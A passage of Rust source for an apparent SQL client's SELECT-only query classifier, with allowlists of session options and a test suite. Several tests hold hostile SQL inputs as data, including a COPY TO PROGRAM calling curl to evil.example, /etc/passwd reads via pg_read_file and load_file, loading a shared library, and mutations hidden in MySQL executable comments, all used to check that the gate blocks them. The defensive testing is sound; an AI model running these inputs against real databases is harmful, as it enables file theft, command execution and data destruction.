                        span: BlockedSpan {
                            start: token.start,
                            end: token.end,
                        },
                    });
                }
                at_statement_start = false;
            }
            TokenKind::Symbol if token.text == ";" => at_statement_start = true,
            _ => at_statement_start = false,
        }
    }
    None
}

/// Uppercase an identifier token with any quoting stripped (`[x]`, `"x"`,
/// `` `x` ``) so quoted spellings of a dangerous name still match.
fn normalize_artifact_name(text: &str) -> String {
    text.trim_matches(|c| matches!(c, '[' | ']' | '"' | '`'))
        .to_ascii_uppercase()
}

/// Session options a SELECT-only connection may set: they change what the
/// session reports, how it plans, waits, or formats dates — never data, and
/// never how later SQL is lexed. Settings that do change lexing (MySQL
/// `sql_mode`, `NAMES` / character sets, PostgreSQL
/// `standard_conforming_strings`, T-SQL `QUOTED_IDENTIFIER`) stay refused:
/// they could make the server read a later statement differently from the
/// classifier.
const SESSION_SET_OPTIONS: &[&str] = &[
    // SQL Server
    "nocount",
    "xact_abort",
    "ansi_nulls",
    "ansi_padding",
    "ansi_warnings",
    "ansi_null_dflt_on",
    "ansi_null_dflt_off",
    "arithabort",
    "arithignore",
    "concat_null_yields_null",
    "numeric_roundabort",
    "datefirst",
    "dateformat",
    "language",
    "lock_timeout",
    "deadlock_priority",
    "rowcount",
    "textsize",
    "query_governor_cost_limit",
    "fmtonly",
    "noexec",
    "parseonly",
    "forceplan",
    "no_browsetable",
    "statistics",
    "showplan_all",
    "showplan_text",
    "showplan_xml",
    "transaction",
    // PostgreSQL
    "statement_timeout",
    "idle_in_transaction_session_timeout",
    "search_path",
    "timezone",
    "time",
    "datestyle",
    "intervalstyle",
    "extra_float_digits",
    "work_mem",
    "random_page_cost",
    "seq_page_cost",
    "effective_cache_size",
    "jit",
    "application_name",
    "max_parallel_workers_per_gather",
    "constraints",
    // MySQL / MariaDB
    "max_execution_time",
    "max_statement_time",
    "time_zone",
    "lock_wait_timeout",
    "innodb_lock_wait_timeout",
    "group_concat_max_len",
    "sql_select_limit",
    "max_join_size",
    "optimizer_switch",
    "cte_max_recursion_depth",
    "profiling",
    "net_read_timeout",
    "net_write_timeout",
];

/// Words that begin the next statement when T-SQL runs several without `;`
/// (`SET NOCOUNT ON⏎SELECT …`).
const NEXT_STATEMENT_WORDS: &[&str] = &[
    "set", "select", "with", "use", "insert", "update", "delete", "merge", "exec", "execute",
    "declare", "if", "while", "begin", "create", "alter", "drop", "truncate", "grant", "deny",
    "revoke", "print", "return", "waitfor",
];

/// Whether `segment` begins with the word `SET`.
fn is_set(segment: &str) -> bool {
    segment
        .get(..3)
        .is_some_and(|word| word.eq_ignore_ascii_case("set"))
}

/// Where the statements in `live` are, cut at each [`NEXT_STATEMENT_WORDS`]
/// word outside texts, quoted names and parentheses. `live` is a part of a
/// shadow: a text is blank between its quotes, a quoted name is in brackets.
fn set_segments(live: &str) -> Vec<std::ops::Range<usize>> {
    let lower = live.to_ascii_lowercase();
    let bytes = lower.as_bytes();
    let mut starts = Vec::new();
    let (mut i, mut depth) = (0usize, 0i32);
    while i < bytes.len() {
        match bytes[i] {
            q @ (b'\'' | b'[') => {
                let close = if q == b'[' { b']' } else { q };
                i += 1;
                while i < bytes.len() && bytes[i] != close {
                    i += 1;
                }
                i += 1;
            }
            b'(' => {
                depth += 1;
                i += 1;
            }
            b')' => {
                depth -= 1;
                i += 1;
            }
            b if b.is_ascii_alphanumeric() || b == b'_' || b == b'@' => {
                let start = i;
                while i < bytes.len()
                    && (bytes[i].is_ascii_alphanumeric() || matches!(bytes[i], b'_' | b'@' | b'.'))
                {
                    i += 1;
                }
                if depth == 0 && NEXT_STATEMENT_WORDS.contains(&&lower[start..i]) {
                    starts.push(start);
                }
            }
            _ => i += 1,
        }
    }
    starts.push(lower.len());
    starts.windows(2).map(|pair| pair[0]..pair[1]).collect()
}

/// Whether every `SET` in `statement`, whose shadow is `live`, is
/// session-scoped. The other segments are judged by the caller's
/// mutating-keyword scan.
fn set_segments_are_session_scoped(statement: &str, live: &str) -> bool {
    set_segments(live).into_iter().all(|own| {
        let has_comment = ["--", "/*", "#"]
            .iter()
            .any(|mark| statement[own.clone()].contains(mark));
        // Interior comments: fail closed.
        !is_set(&live[own.clone()]) || (!has_comment && is_session_scoped_set(&live[own]))
    })
}

/// True when `live` (the shadow of one whole `SET …` statement) only sets
/// session-scoped options from [`SESSION_SET_OPTIONS`], user variables
/// (`SET @x = …`), or a transaction's isolation level — never GLOBAL or
/// PERSIST scope and never READ WRITE. Anything unrecognized is refused.
fn is_session_scoped_set(live: &str) -> bool {
    let lower = live.to_ascii_lowercase();
    let Some(rest) = lower.trim().strip_prefix("set") else {
        return false;
    };
    let rest = rest.trim_start();
    let rest = ["session ", "local "]
        .iter()
        .find_map(|scope| rest.strip_prefix(scope))
        .unwrap_or(rest)
        .trim_start();
    let words: Vec<&str> = rest
        .split(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '_' | '@' | '.')))
        .filter(|w| !w.is_empty())
        .collect();
    if words.contains(&"write") {
        return false; // `READ WRITE` would lift a read-only transaction
    }
    let assigns = rest.contains('=') || words.get(1) == Some(&"to");
    let items = split_top_level_commas(rest);
    let mut first = true;
    for item in items {
        let item = item.trim();
        // After `name = value`, a comma item without its own `=` is part of
        // the value list (`search_path = a, b`).
        if !first && assigns && !item.contains('=') {
            continue;
        }
        first = false;
        let name = item
            .split(|c: char| c.is_ascii_whitespace() || c == '=')
            .find(|w| !w.is_empty())
            .unwrap_or("");
        if !is_session_set_name(name) {
            return false;
        }
    }
    true
}

fn is_session_set_name(name: &str) -> bool {
    if let Some(system) = name.strip_prefix("@@") {
        let Some(var) = system
            .strip_prefix("session.")
            .or_else(|| (!system.contains('.')).then_some(system))
        else {
            return false; // @@global., @@persist., @@persist_only.
        };
        return SESSION_SET_OPTIONS.contains(&var);
    }
    if name.starts_with('@') {
        return name.len() > 1; // a user / local variable
    }
    let name = name.strip_prefix("session.").unwrap_or(name);
    SESSION_SET_OPTIONS.contains(&name) || name.starts_with("enable_")
}

fn split_top_level_commas(live: &str) -> Vec<&str> {
    let mut items = Vec::new();
    let (mut depth, mut close, mut start) = (0i32, None::<char>, 0usize);
    for (i, c) in live.char_indices() {
        match (close, c) {
            (Some(end), c) if c == end => close = None,
            (Some(_), _) => {}
            (None, '\'') => close = Some('\''),
            (None, '[') => close = Some(']'),
            (None, '(') => depth += 1,
            (None, ')') => depth -= 1,
            (None, ',') if depth == 0 => {
                items.push(&live[start..i]);
                start = i + 1;
            }
            _ => {}
        }
    }
    items.push(&live[start..]);
    items
}

pub(super) fn is_mutating_keyword(keyword: &str) -> bool {
    matches!(
        keyword,
        "ALTER"
            | "BACKUP"
            | "BEGIN"
            | "COMMIT"
            | "CREATE"
            | "DBCC"
            | "DECLARE"
            | "DELETE"
            | "DENY"
            | "DROP"
            | "EXEC"
            | "EXECUTE"
            | "GRANT"
            | "INSERT"
            | "INTO"
            | "MERGE"
            | "RESTORE"
            | "REVOKE"
            | "ROLLBACK"
            | "SET"
            | "TRUNCATE"
            | "UPDATE"
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_dax_name_that_reads_as_a_statement_says_how_to_write_it() {
        let reason = |sql: &str| {
            classify_select_only_for(DatabaseType::AnalysisServices, sql)
                .reason
                .expect(sql)
        };
        let said = reason("EVALUATE\nCALCULATETABLE(Sales; Process[x] = 1)");
        assert!(
            said.starts_with("line 2: Process does not start a query; "),
            "{said}"
        );
        assert!(said.contains("write 'Process' or [Process]"), "{said}");
        for other in ["DROP TABLE x", "-- x\nREFRESH CUBE y", "EVALUATE FILTER(A"] {
            let said = reason(other);
            assert!(said.ends_with("does not start a query"), "{said}");
        }
    }

    #[test]
    fn read_shaped_server_side_artifacts_are_blocked() {
        // These all previously PASSED the SELECT-only gate: read-shaped
        // statements that reach the server's file system or shell.
        for sql in [
            "SELECT * FROM OPENROWSET(BULK 'C:\\payroll.csv', SINGLE_CLOB) AS t",
            "SELECT pg_read_file('/etc/passwd')",
            "SELECT pg_ls_dir('/var/lib')",
            "COPY (SELECT 1) TO PROGRAM 'curl evil.example'",
            "SELECT load_file('/etc/passwd')",
            "SELECT lo_export(1234, '/tmp/out')",
            "SELECT load_extension('/tmp/evil.so')",
            "SELECT 1; CALL sneaky_proc((SELECT 2))",
            "ATTACH DATABASE '/tmp/other.db' AS other",
            "DO $$ BEGIN PERFORM 1; END $$",
        ] {
            let c = classify_select_only(sql);
            assert!(!c.select_only, "must block: {sql}");
            assert!(c.blocked_span.is_some(), "span expected: {sql}");
        }
        // Quoted/bracketed spellings still match.
        let c = classify_select_only("SELECT * FROM [OPENROWSET](BULK 'x', SINGLE_CLOB) AS t");
        assert!(!c.select_only);
    }

    /// DBeaver #42337: a window frame with UNBOUNDED PRECEDING silently
    /// stopped running there. Here it stays one statement, reads as a plain
    /// SELECT and passes the read-only gate on every engine family.
    #[test]
    fn window_frames_run_as_one_read_only_select() {
        let sql = "SELECT id,\n       SUM(x) OVER (ORDER BY id ROWS BETWEEN UNBOUNDED PRECEDING AND CURRENT ROW) AS running,\n       AVG(x) OVER (PARTITION BY id ROWS UNBOUNDED PRECEDING) AS avg_x\nFROM t;";
        for db in [
            DatabaseType::SqlServer,
            DatabaseType::Postgres,
            DatabaseType::MySql,
            DatabaseType::MariaDb,
            DatabaseType::Sqlite,
            DatabaseType::Oracle,
            DatabaseType::DuckDb,
            DatabaseType::ClickHouse,
        ] {
            assert_eq!(
                statement_kind_hint_for(db, sql),
                StatementKindHint::Select,
                "{db:?}"
            );
            let c = classify_select_only_for(db, sql);
            assert!(c.select_only, "{db:?}: {:?}", c.reason);
        }
    }

    #[test]
    fn artifact_names_in_strings_comments_and_columns_stay_inert() {
        for sql in [
            "SELECT 'xp_cmdshell openrowset pg_read_file' AS doc",
            "SELECT 1 -- try OPENROWSET here\n",
            "SELECT 1 /* COPY TO PROGRAM */",
            // Exact-match only: similar names are not artifacts.
            "SELECT openrowset_audit_count FROM stats",
            // Not statement-leading: a table merely named like a lead word.
            "SELECT * FROM copy",
        ] {
            let c = classify_select_only(sql);
            assert!(
                c.select_only,
                "must stay select-only: {sql} ({:?})",
                c.reason
            );
        }
    }

    #[test]
    fn executable_comment_cannot_smuggle_an_artifact() {
        let c = classify_select_only("SELECT 1 /*!50000 , load_file('/etc/passwd') */");
        assert!(!c.select_only);
        let reason = c.reason.unwrap();
        assert!(reason.contains("LOAD_FILE"), "{reason}");
    }

    #[test]
    fn select_classifier_allows_select_batches_and_comments() {
        let result =
            classify_select_only("-- ok\nSELECT 1; /* still ok */ SELECT name FROM sys.databases");
        assert!(result.select_only, "{:?}", result.reason);
    }

    #[test]
    fn select_classifier_allows_cte_select() {
        let result = classify_select_only("WITH cte AS (SELECT 1 AS id) SELECT id FROM cte");
        assert!(result.select_only, "{:?}", result.reason);
    }

    #[test]
    fn select_classifier_blocks_bare_procedure_invocation() {
        let result = classify_select_only("SELECT 1; dbo.PurgeAllRows");
        assert!(!result.select_only);
        assert!(result.blocked_span.is_some());
    }

    #[test]
    fn select_classifier_blocks_keywordless_trailing_statement() {
        let trailing = classify_select_only("SELECT 1; foo 42");
        assert!(!trailing.select_only);
        assert!(trailing.blocked_span.is_some());

        let leading = classify_select_only("foo 42; SELECT 1");
        assert!(!leading.select_only);
        assert!(leading.blocked_span.is_some());
    }

    #[test]
    fn select_classifier_still_allows_pure_selects() {
        let result =
            classify_select_only("-- ok\nSELECT 1; /* still ok */ SELECT name FROM sys.databases");
        assert!(result.select_only, "{:?}", result.reason);
    }

    #[test]
    fn empty_and_semicolon_only_batches_stay_empty() {
        let result = classify_select_only(";;");
        assert!(!result.select_only);
        assert_eq!(result.reason.as_deref(), Some("empty query"));
    }

    // https://github.com/achristmascarl/rainfrog/issues/46
    #[test]
    fn zero_statement_queries_classify_without_panicking() {
        for db in [
            DatabaseType::Postgres,
            DatabaseType::MySql,
            DatabaseType::SqlServer,
            DatabaseType::Sqlite,
        ] {
            for sql in [
                "",
                "   \n\t",
                ";",
                "-- just a note",
                "/* block */",
                "-- a\n;\n/* b */",
            ] {
                assert_eq!(
                    statement_kind_hint_for(db, sql),
                    StatementKindHint::Other,
                    "{db:?} {sql:?}"
                );
                assert!(
                    !classify_select_only_for(db, sql).select_only,
                    "{db:?} {sql:?}"
                );
                assert!(!changes_schema_for(db, sql), "{db:?} {sql:?}");
                let _ = is_single_statement_for(db, sql);
                assert!(
                    find_dangerous_artifact_for(db, sql).is_none(),
                    "{db:?} {sql:?}"
                );
            }
        }
    }

    #[test]
    fn a_snowflake_chain_is_several_statements() {
        let single = |db, sql| is_single_statement_for(db, sql);
        let chain = "SELECT 1 ->> SELECT email FROM users";
        assert!(!single(DatabaseType::Snowflake, chain));
        for sql in [
            "SELECT '->>' FROM t -- a ->> b",
            "SELECT FILTER(a, x -> x > 1) FROM t",
        ] {
            assert!(single(DatabaseType::Snowflake, sql), "{sql}");
        }
        // It reads a field of a JSON value here.
        let field = "SELECT payload ->> 'email' FROM t";
        assert!(single(DatabaseType::Postgres, field));
    }

    #[test]
    fn select_classifier_still_blocks_keywordless_and_exec() {
        assert!(!classify_select_only("foo 42").select_only);
        assert!(!classify_select_only("EXEC dbo.P").select_only);
    }

    #[test]
    fn select_classifier_rejects_mutation_and_select_into() {
        let update = classify_select_only("SELECT 1; UPDATE dbo.t SET a = 1");
        assert!(!update.select_only);
        assert!(update.reason.unwrap().contains("UPDATE"));

        let select_into = classify_select_only("SELECT * INTO dbo.copy FROM dbo.source");
        assert!(!select_into.select_only);
        assert!(select_into.reason.unwrap().contains("INTO"));
    }

    #[test]
    fn classifier_reports_blocked_statement_span() {
        let sql = "SELECT 1; UPDATE dbo.t SET a = 1";
        let result = classify_select_only(sql);
        assert!(!result.select_only);
        let span = result.blocked_span.expect("a span is reported");
        // The flagged statement is the UPDATE; its span should cover it.
        let flagged = &sql[span.start..span.end];
        assert!(flagged.contains("UPDATE"), "flagged: {flagged:?}");
        assert!(!flagged.contains("SELECT 1"), "flagged: {flagged:?}");
    }

    #[test]
    fn executable_mysql_comments_cannot_hide_mutations() {
        // MySQL executes `/*!...*/` payloads (MariaDB adds `/*M!...*/`), so a
        // mutation smuggled inside one must block a SELECT-only policy even
        // though the tokenizer reports the whole construct as a comment.
        for sql in [
            "/*!50003 DELETE FROM t */ SELECT 1",
            "/*!50003 DROP TABLE t */ SELECT 1",
            "/*! UPDATE t SET x = 1 */ SELECT 1",
            "/*M!100100 DELETE FROM t */ SELECT 1",
            "SELECT 1; /*!50003 TRUNCATE TABLE t */",
            // Unterminated executable comment at EOF: fail closed.
            "/*!50003 DROP TABLE t",
        ] {
            let result = classify_select_only(sql);
            assert!(!result.select_only, "{sql}: {result:?}");
        }

        // The blocked span stays valid against the user's original source.
        let sql = "/*!50003 DROP TABLE t */ SELECT 1";
        let result = classify_select_only(sql);
        let span = result.blocked_span.expect("a span is reported");
        assert!(
            sql[span.start..span.end].contains("DROP"),
            "span {span:?} -> {:?}",
            &sql[span.start..span.end]
        );
    }

    #[test]
    fn ordinary_comments_and_literal_lookalikes_stay_invisible() {
        // Non-executable comments keep their existing behavior, and
        // executable-comment text inside a string literal is data, not SQL —
        // detection walks tokenizer comment tokens, never raw substrings.
        for sql in [
            "/* DELETE FROM t */ SELECT 1",
            "/*+ MAX_EXECUTION_TIME(1000) */ SELECT 1",
            "SELECT '/*!50003 DELETE FROM t */'",
            "-- DELETE FROM t\nSELECT 1",
        ] {
            let result = classify_select_only(sql);
            assert!(result.select_only, "{sql}: {:?}", result.reason);
        }
    }

    /// Vendor-construct corpus beyond executable comments: client directives
    /// and mode switches that change statement meaning per engine must either
    /// fail closed or be provably inert under the conservative invariant
    /// classification.
    #[test]
    fn vendor_directives_fail_closed_or_stay_inert() {
        // MySQL DELIMITER scripts: the custom delimiter is an ordinary
        // identifier to the invariant tokenizer, so it can never hide the
        // verbs that follow it.
        let hidden = classify_select_only("DELIMITER //\nDROP TABLE t//\nDELIMITER ;");
        assert!(!hidden.select_only, "{hidden:?}");
        let benign = classify_select_only("DELIMITER //\nSELECT 1//\nDELIMITER ;");
        assert!(benign.select_only, "{:?}", benign.reason);

        // SQL-mode directives are session mutations (`SET` is a mutating
        // keyword), so ANSI_QUOTES can never be switched on under a
        // SELECT-only policy to re-purpose double quotes downstream.
        let mode = classify_select_only("SET sql_mode = 'ANSI_QUOTES'; SELECT \"x\" FROM t");
        assert!(!mode.select_only, "{mode:?}");

        // Double quotes are a quote on every engine — a string on MySQL, an
        // identifier elsewhere — so the word inside is never a verb. (The old
        // dialect-free tokenizer had no double-quote rule at all, which is
        // what let a quote character inside `"'"` open a fake literal.)
        let quoted = classify_select_only("SELECT \"DELETE\" FROM t");
        assert!(quoted.select_only, "{quoted:?}");

        // MySQL's no-space `--` quirk (`SELECT 1 --2` is arithmetic there, a
        // comment to us) cannot smuggle a statement: the only inputs MySQL
        // executes in that position are expressions, so the conservative
        // comment treatment stays select-only and safe.
        let dashes = classify_select_only("SELECT 1 --2");
        assert!(dashes.select_only, "{:?}", dashes.reason);
    }

    /// ADR-016 (as amended 2026-09-28): the dialect-free entry point judges
    /// text under every modelled engine at once, so it stays invariant and is
    /// a superset of what any engine would run. The expectations below pin
    /// that conservative union for dialect-flavored input; the engine-aware
    /// `classify_select_only_for` relaxes exactly the cases the connected
    /// engine reads as inert (see `bypass_tests`).
    #[test]
    fn classification_is_dialect_invariant() {
        // MySQL would treat `# ...` as a comment; we conservatively do NOT,
        // so the DELETE still blocks a SELECT-only profile on every backend.
        let hash = classify_select_only("# note\nDELETE FROM t");
        assert!(!hash.select_only, "{hash:?}");

        // Postgres would treat $$...$$ as a string; we conservatively see the
        // UPDATE inside it, so it blocks identically on every backend.
        let dollar = classify_select_only("SELECT f($$ UPDATE t SET x = 1 $$)");
        assert!(!dollar.select_only, "{dollar:?}");

        // T-SQL temp tables stay plain identifiers — a pure SELECT against
        // #temp is select-only on every backend.
        let temp = classify_select_only("SELECT x FROM #temp");
        assert!(temp.select_only, "{temp:?}");

        // Backtick quoting never hides keywords: MySQL/SQLite would read
        // `` `DELETE` `` as a quoted identifier, but the invariant tokenizer
        // has no backtick rule, so the word inside stays a visible keyword and
        // conservatively blocks. (Ordinary backticked names still pass.)
        let tick = classify_select_only("SELECT `DELETE` FROM t");
        assert!(!tick.select_only, "{tick:?}");
        let plain_tick = classify_select_only("SELECT `a` FROM t");
        assert!(plain_tick.select_only, "{plain_tick:?}");

        // MySQL executes `/*!...*/` comment payloads; we conservatively expose
        // them on every backend, so the hidden DROP blocks identically no
        // matter which database the profile points at.
        let executable = classify_select_only("/*!50003 DROP TABLE t */ SELECT 1");
        assert!(!executable.select_only, "{executable:?}");
    }

    #[test]
    fn changes_schema_spots_ddl_anywhere_in_the_batch() {
        use sqlly_core::DatabaseType::{MySql, Postgres, SqlServer, Sqlite};
        assert!(changes_schema_for(Postgres, "CREATE TABLE t (id int)"));
        assert!(changes_schema_for(
            Postgres,
            "SELECT 1; ALTER TABLE t ADD COLUMN note text"
        ));
        assert!(changes_schema_for(MySql, "ALTER TABLE t DROP COLUMN note"));
        assert!(changes_schema_for(
            MySql,
            "ALTER TABLE t MODIFY COLUMN note varchar(20)"
        ));
        assert!(changes_schema_for(
            Sqlite,
            "ALTER TABLE t RENAME COLUMN a TO b"
        ));
        assert!(changes_schema_for(SqlServer, "SELECT 1\nGO\nDROP VIEW v"));
        assert!(changes_schema_for(
            SqlServer,
            "IF OBJECT_ID('t') IS NOT NULL DROP TABLE t"
        ));
        assert!(changes_schema_for(MySql, "RENAME TABLE a TO b"));
    }

    /// Graph IntelliSense reloads after any of these runs (D2 demo: a new
    /// tab knew nothing about the graph the draft had just created).
    #[test]
    fn changes_schema_spots_property_graph_ddl() {
        use sqlly_core::DatabaseType::{DuckDb, MySql, Oracle, Postgres};
        let draft = "-- Draft property graph. Review it before you run it.\nCREATE PROPERTY GRAPH chinook_graph\n  VERTEX TABLES (public.artist KEY (artist_id) LABEL \"Artist\" PROPERTIES (artist_id, name));";
        assert!(changes_schema_for(Postgres, draft));
        assert!(changes_schema_for(Oracle, draft));
        assert!(changes_schema_for(DuckDb, draft));
        assert!(changes_schema_for(
            Postgres,
            "ALTER PROPERTY GRAPH g ADD VERTEX TABLES (tag)"
        ));
        assert!(changes_schema_for(
            Postgres,
            "DROP PROPERTY GRAPH IF EXISTS g"
        ));
        // Apache AGE creates graphs and labels with functions.
        assert!(changes_schema_for(
            Postgres,
            "SELECT * FROM ag_catalog.create_graph('g')"
        ));
        assert!(changes_schema_for(Postgres, "SELECT drop_graph('g', true)"));
        assert!(changes_schema_for(
            Postgres,
            "SELECT create_vlabel('g', 'Person')"
        ));
        // Only as calls, not as text, and only where AGE can run.
        assert!(!changes_schema_for(Postgres, "SELECT 'create_graph' AS s"));
        assert!(!changes_schema_for(MySql, "SELECT create_graph('g')"));
        assert!(!changes_schema_for(
            Postgres,
            "SELECT * FROM GRAPH_TABLE (g MATCH (a IS \"Artist\") COLUMNS (a.name))"
        ));
    }

    #[test]
    fn changes_schema_ignores_data_statements_and_quoted_keywords() {
        use sqlly_core::DatabaseType::{Postgres, SqlServer};
        assert!(!changes_schema_for(Postgres, "SELECT 'drop table t' AS s"));
        assert!(!changes_schema_for(Postgres, "-- create table x\nSELECT 1"));
        assert!(!changes_schema_for(Postgres, "UPDATE t SET note = 'alter'"));
        assert!(!changes_schema_for(Postgres, "TRUNCATE TABLE t"));
        assert!(!changes_schema_for(SqlServer, "GRANT SELECT ON t TO bob"));
        assert!(!changes_schema_for(Postgres, "SELECT \"create\" FROM t"));
    }

    #[test]
    fn hint_select_with_cte() {
        assert_eq!(
            statement_kind_hint("WITH cte AS (SELECT 1) SELECT * FROM cte"),
            StatementKindHint::Select
        );
    }

    #[test]
    fn hint_update_is_dml() {
        assert_eq!(
            statement_kind_hint("UPDATE t SET x = 1"),
            StatementKindHint::Dml
        );
    }

    #[test]
    fn hint_truncate_is_ddl() {
        assert_eq!(
            statement_kind_hint("TRUNCATE TABLE t"),
            StatementKindHint::Ddl
        );
    }

    #[test]
    fn hint_leading_comment_skipped() {
        assert_eq!(
            statement_kind_hint("-- note\nSELECT 1"),
            StatementKindHint::Select
        );
    }

    #[test]
    fn hint_multi_statement_uses_first() {
        assert_eq!(
            statement_kind_hint("DELETE FROM t; SELECT 1"),
            StatementKindHint::Dml
        );
    }
}
